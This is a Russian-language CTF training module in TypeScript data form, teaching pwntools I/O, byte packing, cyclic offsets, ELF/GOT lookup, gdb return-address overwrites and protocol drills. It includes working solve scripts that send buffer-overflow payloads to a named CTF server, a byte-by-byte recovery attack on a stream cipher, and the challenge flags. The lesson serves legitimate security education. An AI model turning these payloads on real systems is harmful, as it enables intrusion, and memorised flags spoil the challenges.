/**
 * Pwn Dojo p02 — «pwntools и RE-дриллы».
 * Теория-первая: модель tube, полный API ввода-вывода, упаковка p32/p64/u64,
 * cyclic, ELF/GOT; затем RE-дрилл: x64 calling convention и вызов функций из gdb;
 * таймеры alarm(1) и протокол-дриллы (Floats, Rusty) как разборы внутри глав.
 * Источник: pwn-course/02-pwntools.md, solutions/g03_pwntools, g01_overflow_mc.
 */
import type { Module } from '@/data/types';
export const p02: Module = {
  id: 'p02',
  title: 'pwntools: автоматизация',
  tagline: 'Полная карта API (process/remote/recvuntil/sendline/p64/cyclic) и RE-дриллы: соглашение о вызовах x64 и «как вызвать функцию из gdb». 80% pwn-будней — аккуратный скрипт вокруг протокола.',
  icon: 'Terminal',
  category: 'pwn',
  chapters: [
    {
      id: 'p02-ch1',
      title: 'Модель pwntools: tube, байты и контекст',
      summary: 'Зачем нужна библиотека, что такое tube (process/remote), почему все данные — bytes и что настраивает context.',
      blocks: [
        {
          type: 'p',
          text: 'Pwntools — это python-библиотека, которая берёт на себя всё скучное в pwn: соединения (`remote`/`process`), упаковку чисел (`p64`/`u64`), парсинг вывода, сборку шеллкодов (`asm`/`shellcraft`), поиск ROP-гаджетов и работу с ELF. Смысл библиотеки — **единый интерфейс tube**: локальный процесс и сетевой сервис управляются одними и теми же командами, поэтому скрипт, отлаженный локально, переключается на сервер заменой одной строки. Это важно дисциплиной: типичный цикл работы — поднять сервис локально (`process("./task")`), довести эксплойт до конца, затем сменить строку на `remote(host, port)` и получить флаг без правок логики.',
        },
        { type: 'table', head: ['Тип tube', 'Что соединяет', 'Когда использовать'], rows: [
          ['`process("./task")`', 'локальный бинарник через stdin/stdout', 'отладка эксплойта: быстрый цикл, свой gdb, свои флаги'],
          ['`remote(host, port)`', 'TCP-сервис (в CTF — тот же бинарь на сервере)', 'финальный запуск: сменить одну строку и забрать флаг'],
          ['`listen(port)`', 'локальный TCP-сервер', 'когда бинарь сам подключается к тебе (reverse-сценарии)'],
          ['`ssh(host, ...)`, `ssh_user`', 'shell на удалённой машине', 'когда эксплойт надо запускать на удалённом окружении'],
        ] },
        {
          type: 'p',
          text: 'Второе правило модели: **все данные — это bytes**, а не строки. Каждая команда ввода-вывода принимает и возвращает `bytes`, поэтому литералы пишутся с префиксом `b`: `b"AAAA"`, `b"%d"`. Смешение `str` и `bytes` — источник половины ошибок новичка (TypeError в самый неподходящий момент), вторая половина — забытый перевод строки там, где сервис читает построчно. Третье правило — **контекст**: `context.arch = "amd64"` говорит всем функциям библиотеки, на какую архитектуру ассемблировать и в каком формате понимать адреса; `context.log_level = "debug"` включает полный дамп обмена, что незаменимо при отладке протокола.',
        },
        {
          type: 'code',
          title: 'Каркас любого pwntools-скрипта',
          lang: 'python',
          runnable: false,
          code: `from pwn import *            # pip install pwntools

context.arch = "amd64"       # целевая архитектура для asm/адресов
context.log_level = "info"   # debug — дамп всего обмена; error — тихий вывод

io = remote("109.233.56.90", 11584)   # сеть; локальная отладка: process("./task")

io.recvuntil(b"> ")          # 1) читать ДО точного маркера
io.sendline(b"1")            # 2) потом отправлять (sendline = данные + \\n)
io.send(b"A" * 0x108 + b"Yesss!")     # send — сырые байты, без перевода строки
print(io.recvall(timeout=5).decode(errors="replace"))
io.interactive()             # ручной режим после автоматизации (шелл/меню)`,
        },
        {
          type: 'callout',
          variant: 'danger',
          title: 'Золотое правило порядка операций',
          text: 'Сначала `recvuntil` точного маркера, потом `send`. Асинхронное «послал всё сразу» ломается на любом сервисе, который задаёт вопросы по очереди: твой ввод улетает в чужой вопрос, ответы съезжают на одну позицию, и ты отлаживаешь фантомный баг, которого в бинаре нет. Если протокол под вопрос — отвечай строго по одному обмену, маркер бери максимально специфичный (`b"name: "`, не `b": "`).',
        },
      ],
    },
    {
      id: 'p02-ch2',
      title: 'API ввода-вывода: recv-семейство и send-семейство',
      summary: 'Точная семантика recvuntil/recvline/recvrepeat/recvall, таймауты и когда какой вызов нужен — на симуляции реального обмена.',
      blocks: [
        {
          type: 'p',
          text: 'Ошибка номер один в pwntools-скриптах — неправильно выбранный способ чтения. Выбор определяет, дождёшься ли ты нужных данных, не зависнешь ли и не съедешь ли по протоколу. Разберём все вызовы точно: `recv(n)` — взять до n байт **как только что-то пришло** (может вернуть меньше); `recvuntil(marker)` — копить буфер, пока не встретится `marker`, вернуть всё до него включительно; `recvline()` — то же с маркером `\\n`; `recvrepeat(timeout)` — собирать данные, пока идут (паузы не страшны); `recvall(timeout)` — читать до закрытия соединения или таймаута, верный выбор под `alarm()`.',
        },
        { type: 'table', head: ['Вызов', 'Когда возвращается', 'Типичное применение'], rows: [
          ['`recvuntil(b"> ")`', 'маркер появился в потоке', 'синхронизация по промпту меню — основа всего'],
          ['`recvline()`', 'пришёл перевод строки', 'однострочные ответы, чтение баннера'],
          ['`recv(n)` / `recv(8)`', 'что-то пришло (до n байт)', 'чтение сырых байтов фиксированной длины: `u64(io.recv(8))`'],
          ['`recvrepeat(2)`', 'пауза > timeout или закрытие', 'собрать весь вывод, не зная его длины'],
          ['`recvall(5)`', 'соединение закрылось или таймаут', 'финальное чтение под alarm(): сервис убьёт соединение сам'],
          ['`sendline(x)` / `send(x)`', 'немедленно', 'строка + `\\n` для scanf/построчных читателей; сырые байты для read()'],
          ['`interactive()`', 'до Ctrl+C', 'после автоматизации: вручную пощёлкать шеллом/меню'],
        ] },
        {
          type: 'p',
          text: 'Чтобы семантика была видна не на словах, смоделируем обмен: положим в буфер ответ сервера и прогоним через него recv-семейство, реализованное на чистом python. Смотри, что возвращает каждый вызов и что остаётся в внутреннем буфере — ровно это и делает настоящий tube.',
        },
        {
          type: 'code',
          title: 'Симуляция recv-семейства на буфере (stdlib)',
          lang: 'python',
          runnable: true,
          code: `class FakeTube:
    """Модель tube: тот же принцип, что у recvuntil/recvline в pwntools."""
    def __init__(self, data):
        self.buf = data
        self.pos = 0

    def recvuntil(self, marker):
        i = self.buf.index(marker, self.pos) + len(marker)   # включая маркер
        out, self.pos = self.buf[self.pos:i], i
        return out

    def recvline(self):
        return self.recvuntil(b"\\n")

    def recvall(self):
        out, self.pos = self.buf[self.pos:], len(self.buf)
        return out

io = FakeTube(b"Welcome to Easy Overflow!\\nWhat is your name? > ")
print("баннер :", io.recvuntil(b"!\\n"))          # до и включая !\\n
print("промпт :", io.recvuntil(b"> "))           # синхронизация по маркеру
print("хвост  :", io.recvall())                  # всё, что осталось

# ошибка, которую ловит симуляция: маркер, встречающийся раньше времени
io2 = FakeTube(b"name: user name: > ")
print("жадный маркер:", io2.recvuntil(b"name: "))   # съел первый name:, а не промпт!`,
        },
        {
          type: 'p',
          text: 'Последняя строка вывода — важное предупреждение: маркер должен быть **уникальным для момента, когда ты готов отвечать**. Если строка `name: ` встречается и в тексте, и в промпте, `recvuntil` остановится на первом вхождении, а твой ввод уйдёт не туда. Практическое правило: брать самый длинный специфичный маркер (`b"your name: > "` вместо `b": "`), а при отладке включать `context.log_level = "debug"` и глазами смотреть дамп обмена. Таймауты у всех recv-вызовов управляются параметром (`recvuntil(..., timeout=5)`) — без него вызов блокируется навсегда, если сервер молчит.',
        },
        {
          type: 'code',
          title: 'Реальный обмен по шагам (Floats, порт 11571)',
          lang: 'text',
          code: `сервер  -> "Give me a double, an int64 and a uint64:\\n"
скрипт  : io.recvrepeat(2)                    # собрать баннер целиком
скрипт  : io.sendline(b"-1.23...e+223 48880... 13117...")
сервер  -> "Now the buffer is: Never gonna giv\\xff you up!\\n...flag..."  
скрипт  : print(io.recvrepeat(3).decode())    # собрал и вывел -> флаг
`,
        },
        {
          type: 'callout',
          variant: 'tip',
          title: 'Чеклист чтения',
          text: 'Знаешь точный конец ответа — `recvuntil`. Ответ однострочный — `recvline`. Длина известна и сырая — `recv(n)`. Длина неизвестна, данные идут потоком — `recvrepeat`. Финальное чтение под alarm() или до закрытия — `recvall`. Не знаешь, что приходит — `context.log_level = "debug"` и посмотреть дамп, потом выбрать маркер.',
        },
      ],
    },
    {
      id: 'p02-ch3',
      title: 'Упаковка данных: p32/p64/u64 и cyclic',
      summary: 'Число ↔ байты little-endian, поиск смещения до адреса возврата паттерном cyclic, символы и GOT через ELF.',
      blocks: [
        {
          type: 'p',
          text: 'Пейлоад — это конкатенация «мусора» и **упакованных чисел**: адресов, значений переменных, длины. Функции `p32`/`p64` переводят число в 4/8 байт little-endian (в x86-64 многобайтовые числа лежат младшим байтом вперёд), а `u32`/`u64` — обратно. Малейшая путаница с шириной или порядком байт — и адрес, который должен был стать `0x401172`, превращается в мусор или наоборот. Поэтому первый раз обязательно прогони round-trip на своих числах: `u64(p64(addr)) == addr`.',
        },
        {
          type: 'code',
          title: 'p32/p64/u64: свои версии и round-trip',
          lang: 'python',
          runnable: true,
          code: `def p32(n): return n.to_bytes(4, "little")
def p64(n): return n.to_bytes(8, "little")
def u32(b): return int.from_bytes(b, "little")
def u64(b): return int.from_bytes(b, "little")

WIN = 0x401172
print("p64(0x401172) =", p64(WIN))            # b"r\\x11\\x40\\x00..." - младший байт первый
print("p32(0xcc07c9) =", p32(0xcc07c9).hex()) # c9 07 cc 00

# round-trip: число -> байты -> число
assert u64(p64(WIN)) == WIN and u32(p32(0xcc07c9)) == 0xcc07c9
print("round-trip: ok")

# почему это важно: одно и то же значение в пейлоаде и в памяти
payload = b"A" * 8 + p64(WIN)
print("что ляжет на fp:", payload[8:].hex(), "->", hex(u64(payload[8:])))`,
        },
        {
          type: 'sub',
          text: 'cyclic: найти смещение, не читая дизасм',
        },
        {
          type: 'p',
          text: 'Когда смещение до адреса возврата непонятно, его находят **паттерном**: `cyclic(N)` генерирует уникальную последовательность, где каждые 4 байта — уникальная подстрока. Ты отправляешь `cyclic(200)` как пейлоад, программа падает, а в gdb смотришь значение `$rsp` (или `rbp+8` в момент `ret`) — это 8 байт паттерна. `cyclic_find(0x6161616c)` возвращает позицию этой подстроки в паттерне — и это готовое смещение до места, куда попадёт `ret`. Динамический способ работает даже когда дизасм обфусцирован.',
        },
        {
          type: 'code',
          title: 'cyclic: паттерн и поиск смещения (stdlib)',
          lang: 'python',
          runnable: true,
          code: `import itertools, string

def cyclic_gen(n):
    # упрощённый аналог pwntools.cyclic: подпоследовательности длиной 4 уникальны
    alphabet = string.ascii_lowercase
    out = bytearray()
    for t in itertools.product(alphabet, repeat=2):
        out += ("".join(t)).encode()
        if len(out) >= n:
            return bytes(out[:n])
    return bytes(out)

def cyclic_find(q):
    pat = cyclic_gen(1024)
    i = pat.find(q)
    return i if i >= 0 else None

pat = cyclic_gen(200)
# картинка краха: в $rsp попало 4 байта паттерна с позиции 40
rsp_bytes = pat[40:44]
print("в rsp:", rsp_bytes, "-> смещение до ret:", cyclic_find(rsp_bytes))

# полный пейлоад, найденный этим способом: мусор нужной длины + адрес win
off = cyclic_find(rsp_bytes)
print("пейлоад: b'A'*%d + p64(WIN)" % off)`,
        },
        {
          type: 'sub',
          text: 'ELF: адреса без Ghidra',
        },
        {
          type: 'p',
          text: 'Класс `ELF("./task")` даёт все адреса, которые нужны в пейлоадах, без декомпилятора: `elf.symbols["win"]` — адрес функции-победителя, `elf.plt["system"]` — адрес вызова system через PLT, `elf.got["puts"]` — адрес слота GOT, где лежит реальный адрес puts после линковки. Для non-PIE бинарей адреса одинаковы при каждом запуске — их можно один раз выписать и вшить в пейлоад. Пример из fptr Reborn (модуль p03): `MY_SYSTEM = 0x401162`, а строка-аргумент собирается из памяти GOT — так адрес GOT-слота входит прямо в пейлоад.',
        },
        {
          type: 'code',
          title: 'ELF/GOT: выписать адреса',
          lang: 'bash',
          runnable: false,
          code: `python3 -c "from pwn import *; e=ELF('./fptr2', checksec=False); print(hex(e.symbols['win']), hex(e.got['puts']), hex(e.plt['system']))"
# 0x401162 0x404018 0x401040   (адреса для конкретной сборки)

# то же самое без pwntools:
nm fptr2 | grep -E " (win|main|system)$"      # адреса символов
objdump -R fptr2 | grep puts                  # GOT-слоты (R_X86_64_JUMP_SLOT)`,
        },
        {
          type: 'callout',
          variant: 'info',
          title: 'Симптом → действие',
          text: 'Пейлоад не сработал и в gdb видно мусор вместо адреса — проверь ширину (p32 vs p64) и порядок байт: `u64(p64(x)) == x`. Смещение до ret неизвестно — cyclic + `cyclic_find($rsp)`. Нужны адреса функций — `ELF(...)`: symbols/plt/got вместо чтения декомпилятора.',
        },
      ],
    },
    {
      id: 'p02-ch4',
      title: 'RE-дрилл: соглашение о вызовах x64 и вызов функций из gdb',
      summary: 'Куда кладутся аргументы при call (rdi/rsi/rdx...), как это читать в дизасме и как из gdb вызвать любую функцию бинаря напрямую.',
      blocks: [
        {
          type: 'p',
          text: 'RE-дрилл — это навык, который превращает декомпил в план эксплойта: понять, **как программа вызывает свои функции**, и научиться вызывать их самому. На x86-64 System V (Linux) первые шесть целочисленных аргументов передаются не через стек, а в регистрах: 1-й в `rdi`, 2-й в `rsi`, 3-й в `rdx`, 4-й в `rcx`, 5-й в `r8`, 6-й в `r9`; остальные — через стек. Возвращаемое значение — в `rax`. Для float-аргументов есть отдельный набор (xmm0-xmm7), но в pwn-задачах почти всё целое и указатели. Прочитал в дизасме `mov edi, 0x402008; call puts` — значит вызывается `puts("строка по адресу 0x402008")`.',
        },
        { type: 'table', head: ['Вызов в C', 'Дизасм x86-64', 'Что читать'], rows: [
          ['`puts(s)`', '`mov rdi, addr; call puts`', 'аргумент 1 в rdi'],
          ['`read(0, buf, n)`', '`mov edx, n; mov rsi, buf; mov edi, 0; call read`', 'fd в rdi, буфер в rsi, длина в rdx — порядок именно такой'],
          ['`system(cmd)`', '`lea rdi, [rip+...]` или `mov rdi, rax; call system`', 'cmd приходит в rdi, часто из регистра после strcpy'],
          ['`sleep(n)`', '`mov edi, n; call sleep`', 'таймер — просто edi'],
          ['`open("f", 0)`', '`mov esi, 0; lea rdi, path; call open`', 'флаги в esi, имя в rdi'],
        ] },
        {
          type: 'p',
          text: 'Зачем это в практике: во-первых, раскладка кадра из модуля p01 всегда читается вместе с вызовами — `read(0, rbp-0x110, 0x400)` в дизасме выглядит как `mov edx, 0x400; lea rax,[rbp-0x110]; mov rsi, rax; mov edi, 0; call read`, и это одновременно показывает и размер дыры, и куда пишут. Во-вторых, из gdb можно **вызвать любую функцию бинаря напрямую** командой `call`: `call (void)yes_print_the_flag()` выполнит её без всякого переполнения, а `call (int)fflush(0)` сбросит буферы, чтобы вывод не потерялся в batch-режиме. Для mic-check задач, где ввода в программе нет вообще, это легальный путь к флагу.',
        },
        {
          type: 'code',
          title: 'Call (mc1): вызвать win-функцию из gdb',
          lang: 'bash',
          runnable: false,
          code: `# Задача: вызвать yes_print_the_flag. Адрес найден в nm/Ghidra: 0x4004f0 (запускать локально).
gdb -q ./mc1 -batch \\\n  -ex "set debuginfod enabled off" \\\n  -ex "break *0x400539" -ex run \\\n  -ex "set *(unsigned long*)$rsp = 0x4004f0" \\\n  -ex "call (int)fflush(0)" \\\n  -ex "call (void)yes_print_the_flag()" \\\n  -ex "call (int)fflush(0)"
# -> spbctf{jumpy_jump_t0_th3_n33ded_func}
#
# Разбор по строкам: break на ret main (0x400539) останавливает программу ДО выхода;
# set *(unsigned long*)$rsp = ... перетирает АДРЕС ВОЗВРАТА, лежащий на верхушке
# стека, на адрес yes_print_the_flag (ret2win руками);
# call (void)yes_print_the_flag() вызывает функцию напрямую — rdi/rsi/rdx в этот
# момент не нужны, у win-функций аргументов нет.`,
        },
        {
          type: 'code',
          title: '31337 (mc3) и QQQ (mc9): патч значения и watchpoint',
          lang: 'bash',
          runnable: false,
          code: `# mc3: программа сравнивает локальную переменную с 31337 (0x7a69). Ввода нет — патчим:
gdb -q ./mc3 -batch \\\n  -ex "break *0x400531" -ex run \\\n  -ex "set {int}($rbp-0x8) = 0x7a69" \\\n  -ex continue
# -> spbctf{w3_g0t_s0me_31337_d00d_over_h3r3}
# Синтаксис set {тип}(адрес) = значение — запись в память с приведением типа.

# mc9: обратная задача — найти адрес инструкции, записавшей значение в 0x602984.
# Аппаратный watchpoint останавливается ПОСЛЕ записи, поэтому rip-2 = адрес инструкции:
gdb -q ./mc9 -batch \\\n  -ex start -ex "watch *(int*)0x602984" -ex continue -ex "info registers rip"
# rip = 0x400e8a -> ответ 0x400e88 (сам mov DWORD PTR [rax],ecx, длина 2 байта)
# -> 0x400e88`,
        },
        {
          type: 'callout',
          variant: 'tip',
          title: 'Когда gdb-вызов легален',
          text: 'Для mic-check задач (ввода нет вообще) вызов функции из gdb или патч памяти — это и есть ожидаемое решение, так же решаются mc1/mc2/mc3/mc9. Для сетевых сервисов gdb применяют на локальной копии, чтобы **понять** раскладку и значения, а финальный пейлоад всё равно строится для удалённого сервиса. Граница одна: не пытайся «решить» живой сервер отладкой — у тебя нет там ptrace-прав, и это не нужно.',
        },
      ],
    },
    {
      id: 'p02-ch5',
      title: 'Таймеры: alarm(1) и экономия round-trip\'ов',
      summary: 'Сколько стоит сетевой обмен, как парсить промпт и отвечать одним send — разбор Auto Overflow 1/2.',
      blocks: [
        {
          type: 'p',
          text: 'Сервисы с `alarm(1)` убивают соединение через секунду после подключения. Секунда — это не «поспеши думать», а конкретный бюджет сетевых обменов: каждый round-trip (послал → дождался) стоит от нескольких миллисекунд в локальной сети до десятков-сотен через интернет, плюс время на `recvuntil`, плюс пинг. Один-два round-trip укладываются в секунду почти всегда; четыре-пять — уже лотерея. Поэтому правило таймерных задач: **вычисли пейлоад целиком до первого send и отправь за один send**. Парсинг промпта происходит из уже прочитанного буфера — это не round-trip, а работа с памятью скрипта.',
        },
        {
          type: 'code',
          title: 'Бюджет секунды: сколько стоит каждый обмен',
          lang: 'python',
          runnable: true,
          code: `ALARM = 1.0                     # секунда до kill
rtt = 0.035                     # 35 мс на один обмен (типично через интернет)
recv_cost = 0.010               # накладные расходы recvuntil

budget = ALARM
steps = 0
while budget > 0:
    steps += 1
    budget -= rtt + recv_cost
    print(f"обмен {steps}: потрачено {(ALARM - budget):.3f} c, осталось {budget:.3f} c")

print()
print("наивный план (3 round-trip):", round(3*(rtt+recv_cost), 3), "c -> успевает?", 3*(rtt+recv_cost) < ALARM)
print("план Auto Overflow (1 recv + 1 send):", round(rtt+recv_cost, 3), "c -> запас", round(ALARM - rtt - recv_cost, 3), "c")`,
        },
        {
          type: 'sub',
          text: 'Auto Overflow 1 (порт 11587): спарсить промпт, ответить одним send',
        },
        {
          type: 'p',
          text: 'Бинарь кладёт целевую строку в `.bss` (`gets()` в `0x601070`, строка на `0x6010b0`, смещение `0x40`) и печатает её прямо в промпте — то есть сервер сам выдаёт то, что нужно перезаписать. План: один `recvuntil(b"to \'")` забирает промпт, из буфера спарсили строку до закрывающей кавычки, затем **один** `send(b"A"*0x40 + secret)`. Никаких recv между read и send — alarm(1) не страшен. Парсер в скрипте ниже — это работа с уже принятыми байтами: `recvuntil` вернул всё до `> `, кавычки в нём видны, строка вырезается срезом.',
        },
        {
          type: 'code',
          title: 'Auto Overflow 1/2: один send на всё (запускать на сервере)',
          lang: 'python',
          runnable: false,
          code: `from pwn import *
context.log_level = "error"      # без логов pwntools — экономим и время, и шум

# --- вариант 1: строка (mc7)
io = remote("109.233.56.90", 11587)
io.recvuntil(b"to \\'")            # единственный recv: до открывающей кавычки
secret = io.recvuntil(b"\\'")[:-1] # строка до закрывающей кавычки (кавычку срезаем)
io.send(b"A" * 0x40 + secret)     # ОДИН send: buf@0x601070 -> string1@0x6010b0
print(io.recvall(timeout=3))      # alarm убьёт сервис -> recvall соберёт вывод
# -> spbctf{how_d1d_y0u_l1ke_the_g37s_func}

# --- вариант 2: число (mc8) — то же, но парсим %d и упаковываем p32
io = remote("109.233.56.90", 11588)
io.recvuntil(b"to \\'")
n = int(io.recvuntil(b"\\'")[:-1])
io.send(b"A" * 0x40 + p32(n))     # number1@0x6010a0: int, 4 байта little-endian
print(io.recvall(timeout=3))
# -> spbctf{w3lp_that_w4s_34sy_aft3r_prev1ous_1}`,
        },
        {
          type: 'callout',
          variant: 'tip',
          title: 'Считай RTT, а не байты',
          text: 'Байты почти бесплатны: один send на 300 байт и один на 30 стоят одинаково. Дороги обмены. Всегда спрашивай: могу ли я вычислить пейлоад целиком до первого send? Если для пейлоада нужны данные из промпта — это один recv, потом один send, потом recvall. Если протокол жёстко требует несколько обменов — убирай всё лишнее между ними (логи, print, time.sleep) и уменьшай таймауты.',
        },
      ],
    },
    {
      id: 'p02-ch6',
      title: 'Протокол-дриллы: Floats и Rusty',
      summary: 'Собрать строку из double/int64/uint64 и побайтово восстановить потоковый шифр — два разбора, где вся сложность в автоматизации.',
      blocks: [
        {
          type: 'p',
          text: 'Протокол-дриллы — задачи, где эксплуатация тривиальна или отсутствует, а вся сложность в автоматизации протокола или в одном реверс-наблюдении. Разберём два: Floats учит переводить **байты в числа и обратно**, Rusty — добывать алгоритм **экспериментом, а не реверсом**.',
        },
        {
          type: 'sub',
          text: 'Floats (порт 11571): строка из трёх чисел',
        },
        {
          type: 'p',
          text: 'Сервис читает `scanf("%lf %ld %lu")` и кладёт три числа подряд в буфер 25 байт: `[0:8] double, [8:16] int64, [16:24] uint64`, 25-й байт обязан остаться нулём. Цель — чтобы в буфере оказалась строка `Never gonna giv\\xff you up!` (24 байта + NUL). Идея: **строка — это просто байты**; байты можно разрезать на три куска по 8 и интерпретировать каждый как число нужного типа. Little-endian гарантирует, что первые 8 байт строки — это double, чьё битовое представление совпадает с этими байтами. Подвох: `\\xff` внутри строки запрещает слать её как строку — но мы и не шлём строку, мы шлём **числа**, а байты собирает сам сервис.',
        },
        {
          type: 'code',
          title: 'Floats: разрез строки на числа и round-trip через %.17g',
          lang: 'python',
          runnable: true,
          code: `import struct

s = b"Never gonna giv\\xff you up!"
assert len(s) == 24

d0, = struct.unpack("<d", s[0:8])       # байты 0..7   -> double
i1, = struct.unpack("<q", s[8:16])      # байты 8..15  -> int64
u2, = struct.unpack("<Q", s[16:24])     # байты 16..23 -> uint64
print("double :", repr(d0))
print("int64  :", i1)
print("uint64 :", u2)

# критическая проверка: scanf прочитает double обратно в ТЕ ЖЕ 8 байт?
# 17 значащих цифр (%.17g) гарантируют round-trip любого double
line = ("%.17g %d %d" % (d0, i1, u2)).encode()
print("строка для sendline:", line)
back = float(line.split(b" ")[0])
assert struct.pack("<d", back) == s[0:8], "double round-trip сломан!"
print("round-trip double: ok -> байты дойдут без искажений")`,
        },
        {
          type: 'code',
          title: 'Floats: финальный обмен (запускать на сервере)',
          lang: 'python',
          runnable: false,
          code: `from pwn import *
import struct
s = b"Never gonna giv\\xff you up!"
d0, = struct.unpack("<d", s[0:8])
i1, = struct.unpack("<q", s[8:16])
u2, = struct.unpack("<Q", s[16:24])
io = remote("109.233.56.90", 11571)
io.recvrepeat(2)                          # собрать баннер целиком
io.sendline(("%.17g %d %d" % (d0, i1, u2)).encode())
print(io.recvrepeat(3).decode(errors="replace"))
# -> spbctf{aaf452e1eb4f815c858047d557caf5ce}`,
        },
        {
          type: 'sub',
          text: 'Rusty: реверс не нужен, если есть одно свойство',
        },
        {
          type: 'p',
          text: 'Бинарь `rusty` — «криптор», шифрующий флаги; даны бинарник и 32 байта шифртекста. Реверс обфусцированного Nim-кода тяжёл, но он и не нужен: серия локальных экспериментов показывает, что шифртекст байта `i` зависит **только от префикса** открытого текста `pt[0..i]`, а не от всего файла. Это свойство потоковых шифров, и на нём стоит классическая атака — **побайтовое восстановление по префиксу**: пишем в `flag.txt` известный префикс + один кандидат, шифруем, сверяем байт `i` шифртекста с целевым; совпал — кандидат угадан, дописываем и идём дальше. Перебор печатного алфавита: около 95 кандидатов на байт, 32 байта — порядка 3000 запусков бинаря, секунды работы.',
        },
        {
          type: 'code',
          title: 'Rusty: модель побайтового восстановления (stdlib)',
          lang: 'python',
          runnable: true,
          code: `import os

# модель "криптора": ct[i] зависит только от префикса pt[0..i]
def encrypt_prefix_dependent(pt, key):
    return bytes(((b ^ key[i % len(key)]) + i) & 0xFF for i, b in enumerate(pt))

key = os.urandom(16)
REAL_PT = b"spbctf{plsnoreverseusedebuggers}"
REAL_CT = encrypt_prefix_dependent(REAL_PT, key)   # "известный шифртекст задачи"

known = b""
alphabet = bytes(range(0x20, 0x7f)) + b"{}"
for i in range(len(REAL_CT)):
    for c in alphabet:
        if encrypt_prefix_dependent(known + bytes([c]), key)[i] == REAL_CT[i]:
            known += bytes([c]); break
print("восстановлено:", known.decode())
print("совпало с исходным:", known == REAL_PT)`,
        },
        {
          type: 'code',
          title: 'Rusty: настоящий цикл против бинаря (запускать локально)',
          lang: 'python',
          runnable: false,
          code: `import subprocess, re
REAL_CT = bytes.fromhex("3bb4f7f36074111ee6f79f7268fb6a6eef90812052c5db3e"
                        "f8151c9151be86c8")
known = b""
for i in range(len(REAL_CT)):
    for c in range(0x20, 0x7f):
        open("flag.txt", "wb").write(known + bytes([c]))
        out = subprocess.run(["./rusty"], capture_output=True).stdout
        ct = re.search(rb"hex: ([0-9a-f]+)", out).group(1)
        if bytes.fromhex(ct.decode())[i] == REAL_CT[i]:
            known += bytes([c]); break
print(known.decode())   # -> spbctf{plsnoreverseusedebuggers}`,
        },
        {
          type: 'callout',
          variant: 'info',
          title: 'Что учат дриллы без переполнений',
          text: 'Converter (порт 11573) — цепочка конвертаций: дисциплина recvuntil по маркерам меню. Maze (11574) — бот-лабиринт: ведение состояния и восстановление после застреваний. Birdy (11570) — угадайка с карточками-подсказками. Общий навык один: надёжно парсить вывод, вести состояние и не съезжать по протоколу. Урок Rusty шире дрилла: перед тем как реверсить обфускацию, спроси — какие данные функция читает, прежде чем писать байт вывода? Одно наблюдение может заменить день реверса.',
        },
      ],
    },
  ],
};
